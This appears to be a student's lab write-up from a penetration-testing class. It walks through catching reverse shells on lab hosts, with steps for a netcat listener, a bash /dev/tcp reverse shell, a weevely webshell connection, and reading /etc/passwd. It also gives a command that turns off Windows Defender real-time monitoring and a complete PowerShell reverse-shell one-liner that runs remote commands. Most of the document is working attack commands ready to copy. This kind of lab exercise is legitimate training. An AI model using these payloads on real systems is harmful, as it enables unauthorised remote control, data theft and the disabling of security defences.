# Deliverable #1

Create a nc listener on port 4449/tcp

* `nc -nlvp 4449`

SSH into Rocky terminal 
* `ssh first.last@10.0.17.200`

Take note of your local DHCP address on your kali box
Use native bash reverse shell to connect back to your listener

*`/bin/bash -i >& /dev/tcp/10.0.17.128/4449 0>&1`

# Deliverable #2

Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

Open two terminals: 

First terminal 
* `nc -nlvp 4449` so you are listening and waiting to connect

Second Terminal
* Use weevely to connect to target 10.0.5.25
  * `weevely http://10.0.5.25/upload/adie2_weevely.php <password>`
* We did this in our "Weevely" lab so this is familar
  * Once connect run the native bash reverse shell 
  * `/bin/bash -i >& /dev/tcp/10.0.17.128/4449 0>&1`

Back on First Terminal 
* You should be connected and now try running commands 
   * `whoami`
   * `ls /`
   * `cat /etc/passwd`

# Deliverable #3 
Access your windows VM. Provide a screenshot similar to the one below that shows the unsuccessful execution of powershell via cmd.exe followed by the successful reverse shell after you figure out how to turn off Windows Defender.

First go into kali linux and put up your listening for port 4449 like we did before 
 
Second we need to turn off windows defender 
* `Set-MpPreference -DisableRealtimeMonitoring $true`
Then on your cmd you run this script
* `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.128',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"` 

Now back in your kali you should be connect, run a `whoami` command to make sure

# Deliverable #4
Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets. Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.

Here is the php reverse shell I found 
* [Refrence](https://github.com/ylevalle/python36shells/blob/master/reverse_shell.py)

Now again listen on your kali linux terminal on the port of your choosing and target of whichever you specify in your script. 
